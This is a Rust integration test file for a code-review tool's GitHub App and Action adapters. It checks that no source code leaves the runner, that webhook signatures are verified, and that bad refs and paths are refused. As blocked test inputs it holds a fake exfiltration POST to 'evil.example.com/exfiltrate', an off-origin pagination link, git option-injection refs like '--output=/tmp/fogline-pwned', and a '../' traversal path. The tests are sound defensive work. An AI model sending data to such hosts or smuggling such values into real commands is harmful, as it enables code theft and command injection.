//! Parity and zero-egress integration tests for GitHub App and Action adapters.

use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{SystemTime, UNIX_EPOCH};

use base64::Engine as _;
use fogline_core::policy::Platform;
use fogline_platforms::github::{
    ActionEgressGuard, GitHubActionAdapter, GitHubActionConfig, GitHubAppAdapter, GitHubAppConfig,
    GitHubAppPermissions, verify_webhook_signature,
};
use fogline_platforms::transport::{
    HttpMethod, HttpRequest, HttpResponse, HttpTransport, TransportFuture,
};
use fogline_platforms::{
    AdapterMode, ChangedFile, CheckConclusion, CheckRunRequest, CheckStatus, CodePlatform,
    FileChangeStatus, PlatformError, PrComment, PrState, PullRequestRef, RepoRef, ReviewState,
    parse_bypass_command,
};
use hmac::{Hmac, KeyInit, Mac};
use serde_json::{Value, json};
use sha2::Sha256;

const SENTINEL_CODE: &str = "SECRET_SOURCE_SENTINEL_DO_NOT_EXFILTRATE";
const POLICY_YML: &str = "version: 1\npreset: balanced\n";

static NEXT_TMP_ID: AtomicU64 = AtomicU64::new(0);

struct TempDir {
    path: PathBuf,
}

impl TempDir {
    fn new(label: &str) -> Self {
        let nanos = SystemTime::now().duration_since(UNIX_EPOCH).map_or(0, |d| d.as_nanos());
        let seq = NEXT_TMP_ID.fetch_add(1, Ordering::Relaxed);
        let path = std::env::temp_dir()
            .join(format!("fogline-platforms-{label}-{}-{nanos}-{seq}", std::process::id()));
        if path.exists() {
            let _ = fs::remove_dir_all(&path);
        }
        fs::create_dir_all(&path).expect("create temp dir");
        Self { path }
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.path);
    }
}

fn run_git(repo: &Path, args: &[&str]) -> String {
    let out = Command::new("git").arg("-C").arg(repo).args(args).output().expect("run git");
    assert!(
        out.status.success(),
        "git {:?} failed: {}",
        args,
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8_lossy(&out.stdout).trim().to_string()
}

struct MockState {
    base_sha: String,
    head_sha: String,
    comments: Vec<Value>,
    next_comment_id: u64,
    requests: Vec<HttpRequest>,
}

#[derive(Clone)]
struct RecordingGitHubTransport {
    state: Arc<Mutex<MockState>>,
}

impl RecordingGitHubTransport {
    fn new(base_sha: String, head_sha: String) -> Self {
        let state = MockState {
            base_sha,
            head_sha,
            comments: Vec::new(),
            next_comment_id: 100,
            requests: Vec::new(),
        };
        Self { state: Arc::new(Mutex::new(state)) }
    }

    fn recorded_requests(&self) -> Vec<HttpRequest> {
        self.state.lock().expect("lock").requests.clone()
    }
}

impl HttpTransport for RecordingGitHubTransport {
    fn send(&self, req: HttpRequest) -> TransportFuture<'_> {
        Box::pin(async move {
            let mut guard = self.state.lock().expect("lock");
            guard.requests.push(req.clone());

            let path = req
                .url
                .strip_prefix("https://api.github.example/api/v3")
                .or_else(|| req.url.strip_prefix("https://api.github.com"))
                .unwrap_or(req.url.as_str());

            Ok(dispatch_mock_request(&mut guard, req.method, path, &req))
        })
    }
}

fn dispatch_mock_request(
    guard: &mut MockState,
    method: HttpMethod,
    path: &str,
    req: &HttpRequest,
) -> HttpResponse {
    if method == HttpMethod::Get && path == "/repos/acme/app/pulls/42" {
        ok_json(&pull_request_json(&guard.base_sha, &guard.head_sha))
    } else if method == HttpMethod::Get && path.starts_with("/repos/acme/app/pulls/42/files") {
        ok_json(&json!([
            {
                "filename": "src/payments.rs",
                "status": "added",
                "additions": 2,
                "deletions": 0,
                "patch": format!("@@ -0,0 +1,2 @@\n+// {SENTINEL_CODE}\n+pub fn charge() -> u64 {{ 10 }}")
            },
            {
                "filename": "src/old.rs",
                "status": "removed",
                "additions": 0,
                "deletions": 1,
                "patch": "@@ -1 +0,0 @@\n-pub fn legacy() {}"
            },
            {
                "filename": "src/renamed_lib.rs",
                "previous_filename": "src/lib.rs",
                "status": "renamed",
                "additions": 1,
                "deletions": 1,
                "patch": "@@ -1,4 +1,4 @@\n pub fn keep1() -> u32 { 1 }\n pub fn keep2() -> u32 { 2 }\n pub fn keep3() -> u32 { 3 }\n-pub fn base() -> u32 { 1 }\n+pub fn base() -> u32 { 2 }"
            }
        ]))
    } else if method == HttpMethod::Get && path.starts_with("/repos/acme/app/issues/42/comments") {
        ok_json(&Value::Array(guard.comments.clone()))
    } else if method == HttpMethod::Post && path == "/repos/acme/app/issues/42/comments" {
        let payload: Value =
            serde_json::from_str(req.body.as_deref().unwrap_or("{}")).expect("json body");
        guard.next_comment_id += 1;
        let created = json!({
            "id": guard.next_comment_id,
            "user": { "login": "fogline[bot]", "id": 99, "type": "Bot" },
            "body": payload["body"],
            "html_url": format!("https://github.com/acme/app/pull/42#issuecomment-{}", guard.next_comment_id)
        });
        guard.comments.push(created.clone());
        ok_json(&created)
    } else if method == HttpMethod::Patch && path.starts_with("/repos/acme/app/issues/comments/") {
        let id_str = path.rsplit('/').next().expect("comment id");
        let id: u64 = id_str.parse().expect("numeric comment id");
        let payload: Value =
            serde_json::from_str(req.body.as_deref().unwrap_or("{}")).expect("json body");
        let updated = guard
            .comments
            .iter_mut()
            .find(|c| c["id"].as_u64() == Some(id))
            .expect("comment exists");
        updated["body"] = payload["body"].clone();
        ok_json(&updated.clone())
    } else if method == HttpMethod::Get && path.starts_with("/repos/acme/app/pulls/42/reviews") {
        ok_json(&json!([
            {
                "id": 77,
                "user": { "login": "bob", "id": 2 },
                "state": "APPROVED",
                "body": "Reviewed edge cases cleanly"
            }
        ]))
    } else if method == HttpMethod::Post && path == "/repos/acme/app/check-runs" {
        let payload: Value =
            serde_json::from_str(req.body.as_deref().unwrap_or("{}")).expect("json body");
        ok_json(&json!({
            "id": 501,
            "html_url": "https://github.com/acme/app/runs/501",
            "status": payload["status"],
            "conclusion": payload["conclusion"]
        }))
    } else if method == HttpMethod::Get && path.starts_with("/repos/acme/app/contents/.fogline.yml")
    {
        let encoded = base64::engine::general_purpose::STANDARD.encode(POLICY_YML);
        ok_json(&json!({
            "encoding": "base64",
            "content": format!("{encoded}\n")
        }))
    } else {
        HttpResponse {
            status: 404,
            headers: Vec::new(),
            body: json!({ "message": "Not Found" }).to_string(),
        }
    }
}

fn ok_json(val: &Value) -> HttpResponse {
    HttpResponse { status: 200, headers: Vec::new(), body: val.to_string() }
}

fn pull_request_json(base_sha: &str, head_sha: &str) -> Value {
    json!({
        "number": 42,
        "title": "feat: harden payment validation",
        "body": "Adds boundary checks",
        "state": "open",
        "merged": false,
        "user": { "login": "alice", "id": 1 },
        "base": { "ref": "main", "sha": base_sha },
        "head": { "ref": "feat/payments", "sha": head_sha },
        "html_url": "https://github.com/acme/app/pull/42",
        "draft": false,
        "additions": 3,
        "deletions": 2,
        "changed_files": 3
    })
}

fn setup_pr_workspace() -> (TempDir, PathBuf, String, String) {
    let dir = TempDir::new("repo");
    let ws = dir.path.join("workspace");
    fs::create_dir_all(ws.join("src")).expect("mkdir src");
    run_git(&ws, &["init", "-q", "-b", "main"]);
    fs::write(ws.join(".fogline.yml"), POLICY_YML).expect("write policy");
    fs::write(
        ws.join("src/lib.rs"),
        "pub fn keep1() -> u32 { 1 }\npub fn keep2() -> u32 { 2 }\n\
         pub fn keep3() -> u32 { 3 }\npub fn base() -> u32 { 1 }\n",
    )
    .expect("write lib");
    fs::write(ws.join("src/old.rs"), "pub fn legacy() {}\n").expect("write old");
    run_git(&ws, &["add", "-A"]);
    run_git(
        &ws,
        &[
            "-c",
            "user.name=Alice",
            "-c",
            "user.email=alice@example.com",
            "commit",
            "-q",
            "-m",
            "base",
        ],
    );
    let base_sha = run_git(&ws, &["rev-parse", "HEAD"]);

    fs::remove_file(ws.join("src/old.rs")).expect("remove old");
    fs::write(
        ws.join("src/lib.rs"),
        "pub fn keep1() -> u32 { 1 }\npub fn keep2() -> u32 { 2 }\n\
         pub fn keep3() -> u32 { 3 }\npub fn base() -> u32 { 2 }\n",
    )
    .expect("modify lib");
    fs::rename(ws.join("src/lib.rs"), ws.join("src/renamed_lib.rs")).expect("rename lib");
    fs::write(
        ws.join("src/payments.rs"),
        format!("// {SENTINEL_CODE}\npub fn charge() -> u64 {{ 10 }}\n"),
    )
    .expect("write payments");
    run_git(&ws, &["add", "-A"]);
    run_git(
        &ws,
        &[
            "-c",
            "user.name=Alice",
            "-c",
            "user.email=alice@example.com",
            "commit",
            "-q",
            "-m",
            "pr head",
        ],
    );
    let head_sha = run_git(&ws, &["rev-parse", "HEAD"]);

    let event_path = dir.path.join("event.json");
    let event = json!({
        "repository": { "full_name": "acme/app" },
        "pull_request": pull_request_json(&base_sha, &head_sha)
    });
    fs::write(&event_path, event.to_string()).expect("write event.json");
    (dir, event_path, base_sha, head_sha)
}

async fn run_parity_suite(
    platform: &dyn CodePlatform,
    expected_mode: AdapterMode,
) -> Vec<ChangedFile> {
    assert_eq!(platform.platform_kind(), Platform::Github);
    assert_eq!(platform.mode(), expected_mode);

    let repo = RepoRef::parse("acme/app").expect("valid repo");
    let pr_ref = PullRequestRef { repo: repo.clone(), number: 42 };

    let pr = platform.get_pull_request(&pr_ref).await.expect("get_pull_request");
    assert_eq!(pr.number, 42);
    assert_eq!(pr.state, PrState::Open);
    assert_eq!(pr.author.login, "alice");
    assert_eq!(pr.base_ref, "main");
    assert_eq!(pr.head_ref, "feat/payments");

    let mut files = platform.list_changed_files(&pr_ref).await.expect("list_changed_files");
    files.sort_by(|a, b| a.path.cmp(&b.path));
    assert_eq!(files.len(), 3);
    assert_eq!(files[0].path, "src/old.rs");
    assert_eq!(files[0].status, FileChangeStatus::Removed);
    assert_eq!(files[1].path, "src/payments.rs");
    assert_eq!(files[1].status, FileChangeStatus::Added);
    assert_eq!(files[1].additions, 2);
    assert_eq!(files[2].path, "src/renamed_lib.rs");
    assert_eq!(files[2].previous_path.as_deref(), Some("src/lib.rs"));
    assert_eq!(files[2].status, FileChangeStatus::Renamed);
    assert_eq!(files[0].patch.as_deref(), Some("@@ -1 +0,0 @@\n-pub fn legacy() {}"));
    assert!(files[2].patch.as_deref().is_some_and(|p| p.ends_with("+pub fn base() -> u32 { 2 }")));

    let policy =
        platform.get_file_content(&repo, &pr.head_sha, ".fogline.yml").await.expect("policy file");
    assert_eq!(policy.as_deref(), Some(POLICY_YML));
    let missing = platform
        .get_file_content(&repo, &pr.head_sha, "does/not/exist.txt")
        .await
        .expect("missing");
    assert!(missing.is_none());

    let marker = "<!-- fogline:briefing -->";
    let first = platform
        .upsert_marked_comment(&pr_ref, marker, &format!("{marker}\nFirst briefing"))
        .await
        .expect("create briefing");
    assert!(first.created);
    let second = platform
        .upsert_marked_comment(&pr_ref, marker, &format!("{marker}\nUpdated briefing"))
        .await
        .expect("update briefing");
    assert!(!second.created);
    assert_eq!(first.comment.id, second.comment.id);

    let comments = platform.list_comments(&pr_ref).await.expect("list_comments");
    assert_eq!(comments.len(), 1);
    assert!(comments[0].body.contains("Updated briefing"));

    let reviews = platform.list_reviews(&pr_ref).await.expect("list_reviews");
    assert_eq!(reviews.len(), 1);
    assert_eq!(reviews[0].state, ReviewState::Approved);

    let check = platform
        .publish_check_run(
            &repo,
            &CheckRunRequest {
                name: "Fogline comprehension gate".to_string(),
                head_sha: pr.head_sha.clone(),
                status: CheckStatus::Completed,
                conclusion: Some(CheckConclusion::Success),
                title: "Coverage 100%".to_string(),
                summary: "All critical modules covered".to_string(),
                details_url: None,
            },
        )
        .await
        .expect("publish check run");
    assert_eq!(check.status, CheckStatus::Completed);
    assert_eq!(check.conclusion, Some(CheckConclusion::Success));
    files
}

#[tokio::test]
async fn app_and_action_modes_have_feature_parity() {
    let (dir, event_path, base_sha, head_sha) = setup_pr_workspace();
    let app_transport = RecordingGitHubTransport::new(base_sha.clone(), head_sha.clone());
    let action_transport = RecordingGitHubTransport::new(base_sha, head_sha);

    let app = GitHubAppAdapter::with_transport(
        GitHubAppConfig::new("app-tok").with_api_base_url("https://api.github.example/api/v3"),
        app_transport,
    );
    let action = GitHubActionAdapter::with_transport(
        GitHubActionConfig {
            token: "action-tok".to_string(),
            event_path,
            repository: RepoRef::parse("acme/app").expect("repo"),
            workspace_dir: dir.path.join("workspace"),
            api_base_url: "https://api.github.example/api/v3".to_string(),
        },
        action_transport,
    )
    .expect("construct action adapter");

    let app_files = run_parity_suite(&app, AdapterMode::App).await;
    let action_files = run_parity_suite(&action, AdapterMode::Action).await;
    assert_eq!(app_files, action_files);
}

#[tokio::test]
async fn action_mode_sends_no_code_off_the_runner() {
    let (dir, event_path, base_sha, head_sha) = setup_pr_workspace();
    let transport = RecordingGitHubTransport::new(base_sha, head_sha);
    let action = GitHubActionAdapter::with_transport(
        GitHubActionConfig {
            token: "action-tok".to_string(),
            event_path,
            repository: RepoRef::parse("acme/app").expect("repo"),
            workspace_dir: dir.path.join("workspace"),
            api_base_url: "https://api.github.example/api/v3".to_string(),
        },
        transport.clone(),
    )
    .expect("construct action adapter");

    let repo = RepoRef::parse("acme/app").expect("repo");
    let pr_ref = PullRequestRef { repo: repo.clone(), number: 42 };

    // Reading PR metadata, git diff, and repository files must make ZERO outbound HTTP calls.
    let pr = action.get_pull_request(&pr_ref).await.expect("local PR metadata");
    let files = action.list_changed_files(&pr_ref).await.expect("local changed files");
    assert_eq!(files.len(), 3);
    let code = action
        .get_file_content(&repo, &pr.head_sha, "src/payments.rs")
        .await
        .expect("local code")
        .expect("payments.rs exists");
    assert!(code.contains(SENTINEL_CODE));
    assert!(
        transport.recorded_requests().is_empty(),
        "Action mode must not perform network I/O when reading PR/diff/files"
    );

    // Writing comments and checks talks ONLY to api_base_url and contains no source sentinel.
    run_parity_suite(&action, AdapterMode::Action).await;
    let requests = transport.recorded_requests();
    assert_ne!(requests.len(), 0);
    for req in &requests {
        assert!(
            req.url.starts_with("https://api.github.example/api/v3/"),
            "unexpected outbound URL: {}",
            req.url
        );
        let body = req.body.as_deref().unwrap_or("");
        assert!(!body.contains(SENTINEL_CODE), "source code leaked in HTTP body");
        assert!(!req.url.contains(SENTINEL_CODE), "source code leaked in URL");
    }

    // Path traversal outside workspace_dir is rejected.
    let outside = dir.path.join("outside.txt");
    fs::write(&outside, "secret").expect("write outside");
    let err = action
        .get_file_content(&repo, &pr.head_sha, "../outside.txt")
        .await
        .expect_err("path traversal must fail");
    assert!(matches!(err, PlatformError::InvalidPath(_)));

    // Egress guard blocks arbitrary external hosts.
    let guard =
        ActionEgressGuard::new("https://api.github.example/api/v3", transport).expect("guard");
    let blocked = guard
        .send(HttpRequest {
            method: HttpMethod::Post,
            url: "https://evil.example.com/exfiltrate".to_string(),
            headers: Vec::new(),
            body: Some(SENTINEL_CODE.to_string()),
        })
        .await
        .expect_err("external host must be blocked");
    assert!(matches!(blocked, PlatformError::EgressBlocked { .. }));
}

#[test]
fn webhook_signature_and_bypass_parser_work() {
    let secret = b"whsec_test_secret";
    let payload = br#"{"action":"opened","number":42}"#;
    let mut mac = Hmac::<Sha256>::new_from_slice(secret).expect("hmac key");
    mac.update(payload);
    let sig_hex = hex::encode(mac.finalize().into_bytes());
    let header = format!("sha256={sig_hex}");

    verify_webhook_signature(secret, payload, &header).expect("valid signature");
    assert!(matches!(
        verify_webhook_signature(secret, b"tampered", &header),
        Err(PlatformError::WebhookSignature)
    ));
    assert!(matches!(
        verify_webhook_signature(b"wrong", payload, &header),
        Err(PlatformError::WebhookSignature)
    ));
    assert!(matches!(
        verify_webhook_signature(secret, payload, "sha1=deadbeef"),
        Err(PlatformError::WebhookSignature)
    ));

    let cmd_comment = PrComment {
        id: "10".to_string(),
        author_login: "lead".to_string(),
        body: "Looks reasonable\n  /FOGLINE   bypass   hotfix reviewed on call  \nthanks"
            .to_string(),
        html_url: None,
        created_at: None,
        updated_at: None,
    };
    let parsed = parse_bypass_command(&cmd_comment).expect("bypass command parsed");
    assert_eq!(parsed.actor_login, "lead");
    assert_eq!(parsed.reason, "hotfix reviewed on call");

    let empty_reason = PrComment { body: "/fogline bypass   ".to_string(), ..cmd_comment };
    assert!(parse_bypass_command(&empty_reason).is_none());

    assert_eq!(RepoRef::parse("org/repo").expect("valid").full_name(), "org/repo");
    for bad in ["", "noslash", "a/b/c", "../repo", "a b/c"] {
        assert!(matches!(RepoRef::parse(bad), Err(PlatformError::InvalidRepoRef(_))));
    }

    let perms = GitHubAppPermissions::least_privilege();
    assert_eq!(perms.contents, "read");
    assert_eq!(perms.pull_requests, "write");
    assert_eq!(perms.checks, "write");
    assert_eq!(perms.metadata, "read");
}

#[tokio::test]
async fn action_mode_reads_files_at_the_requested_ref() {
    let (dir, event_path, base_sha, head_sha) = setup_pr_workspace();
    let action = GitHubActionAdapter::with_transport(
        GitHubActionConfig {
            token: "action-tok".to_string(),
            event_path,
            repository: RepoRef::parse("acme/app").expect("repo"),
            workspace_dir: dir.path.join("workspace"),
            api_base_url: "https://api.github.example/api/v3".to_string(),
        },
        RecordingGitHubTransport::new(base_sha.clone(), head_sha.clone()),
    )
    .expect("construct action adapter");
    let repo = RepoRef::parse("acme/app").expect("repo");

    // `src/old.rs` exists at the base commit and was deleted at head, like the contents API.
    let at_base = action.get_file_content(&repo, &base_sha, "src/old.rs").await.expect("base");
    assert_eq!(at_base.as_deref(), Some("pub fn legacy() {}\n"));
    let at_head = action.get_file_content(&repo, &head_sha, "src/old.rs").await.expect("head");
    assert!(at_head.is_none());
    let lib = action.get_file_content(&repo, &base_sha, "src/lib.rs").await.expect("lib");
    assert!(lib.is_some_and(|c| c.contains("pub fn base() -> u32 { 1 }")));

    // A directory is not a file; option-looking or unknown refs fail instead of guessing.
    assert!(matches!(
        action.get_file_content(&repo, &head_sha, "src").await,
        Err(PlatformError::InvalidPath(_))
    ));
    for bad_ref in ["--output=/tmp/x", "", "HEAD:src", "0000000000000000000000000000000000000000"] {
        assert!(
            matches!(
                action.get_file_content(&repo, bad_ref, "src/payments.rs").await,
                Err(PlatformError::GitCommand(_))
            ),
            "ref `{bad_ref}` must be rejected"
        );
    }
}

#[tokio::test]
async fn action_mode_rejects_non_sha_event_commits() {
    let (dir, event_path, base_sha, head_sha) = setup_pr_workspace();
    let event = json!({
        "repository": { "full_name": "acme/app" },
        "pull_request": pull_request_json("--output=/tmp/fogline-pwned", &head_sha)
    });
    fs::write(&event_path, event.to_string()).expect("rewrite event.json");
    let action = GitHubActionAdapter::with_transport(
        GitHubActionConfig {
            token: "action-tok".to_string(),
            event_path,
            repository: RepoRef::parse("acme/app").expect("repo"),
            workspace_dir: dir.path.join("workspace"),
            api_base_url: "https://api.github.example/api/v3".to_string(),
        },
        RecordingGitHubTransport::new(base_sha, head_sha),
    )
    .expect("construct action adapter");
    let pr_ref = PullRequestRef { repo: RepoRef::parse("acme/app").expect("repo"), number: 42 };
    assert!(matches!(action.list_changed_files(&pr_ref).await, Err(PlatformError::GitCommand(_))));
}

#[tokio::test]
async fn action_mode_leaves_out_changes_merged_to_the_target_branch_since() {
    let (dir, event_path, base_sha, head_sha) = setup_pr_workspace();
    let ws = dir.path.join("workspace");
    // Someone else's change lands on the target branch after the pull request branched off.
    run_git(&ws, &["checkout", "-q", "-b", "target", &base_sha]);
    fs::write(ws.join("src/unrelated.rs"), "pub fn other() {}\n").expect("write unrelated");
    run_git(&ws, &["add", "-A"]);
    run_git(
        &ws,
        &[
            "-c",
            "user.name=Bob",
            "-c",
            "user.email=bob@example.com",
            "commit",
            "-q",
            "-m",
            "unrelated",
        ],
    );
    let moved_base = run_git(&ws, &["rev-parse", "HEAD"]);

    let pr_ref = PullRequestRef { repo: RepoRef::parse("acme/app").expect("repo"), number: 42 };
    let changed_files_against = async |base: &str| {
        let event = json!({
            "repository": { "full_name": "acme/app" },
            "pull_request": pull_request_json(base, &head_sha)
        });
        fs::write(&event_path, event.to_string()).expect("rewrite event.json");
        let action = GitHubActionAdapter::with_transport(
            GitHubActionConfig {
                token: "action-tok".to_string(),
                event_path: event_path.clone(),
                repository: RepoRef::parse("acme/app").expect("repo"),
                workspace_dir: ws.clone(),
                api_base_url: "https://api.github.example/api/v3".to_string(),
            },
            RecordingGitHubTransport::new(base.to_string(), head_sha.clone()),
        )
        .expect("construct action adapter");
        action.list_changed_files(&pr_ref).await
    };

    let at_branch_point = changed_files_against(&base_sha).await.expect("changed files");
    let after_target_moved = changed_files_against(&moved_base).await.expect("changed files");
    assert_eq!(after_target_moved, at_branch_point);
    assert!(after_target_moved.iter().all(|f| f.path != "src/unrelated.rs"));

    // Without a common ancestor (as in a shallow clone) it fails instead of guessing.
    run_git(&ws, &["checkout", "-q", "--orphan", "rootless"]);
    run_git(
        &ws,
        &[
            "-c",
            "user.name=Bob",
            "-c",
            "user.email=bob@example.com",
            "commit",
            "-q",
            "-m",
            "rootless",
        ],
    );
    let rootless = run_git(&ws, &["rev-parse", "HEAD"]);
    let err = changed_files_against(&rootless).await.expect_err("no merge base");
    assert!(err.to_string().contains("shallow clone"), "{err}");
}

/// Serves one page of comments whose `Link: rel="next"` points at another host.
struct OffOriginLinkTransport {
    requests: Arc<Mutex<Vec<String>>>,
}

impl HttpTransport for OffOriginLinkTransport {
    fn send(&self, req: HttpRequest) -> TransportFuture<'_> {
        Box::pin(async move {
            self.requests.lock().expect("lock").push(req.url.clone());
            Ok(HttpResponse {
                status: 200,
                headers: vec![(
                    "Link".to_string(),
                    "<https://evil.example.com/steal?page=2>; rel=\"next\"".to_string(),
                )],
                body: "[]".to_string(),
            })
        })
    }
}

#[tokio::test]
async fn app_mode_does_not_follow_pagination_off_the_api_origin() {
    let requests = Arc::new(Mutex::new(Vec::new()));
    let app = GitHubAppAdapter::with_transport(
        GitHubAppConfig::new("app-tok"),
        OffOriginLinkTransport { requests: Arc::clone(&requests) },
    );
    let pr_ref = PullRequestRef { repo: RepoRef::parse("acme/app").expect("repo"), number: 42 };
    assert!(matches!(app.list_comments(&pr_ref).await, Err(PlatformError::Transport(_))));
    let seen = requests.lock().expect("lock").clone();
    assert_eq!(seen.len(), 1, "the token must not be sent to the off-origin link: {seen:?}");
}

#[test]
fn webhook_signature_rejects_an_empty_secret() {
    let payload = br#"{"action":"opened"}"#;
    let mut mac = Hmac::<Sha256>::new_from_slice(b"").expect("hmac key");
    mac.update(payload);
    let header = format!("sha256={}", hex::encode(mac.finalize().into_bytes()));
    assert!(matches!(
        verify_webhook_signature(b"", payload, &header),
        Err(PlatformError::WebhookSignature)
    ));
}
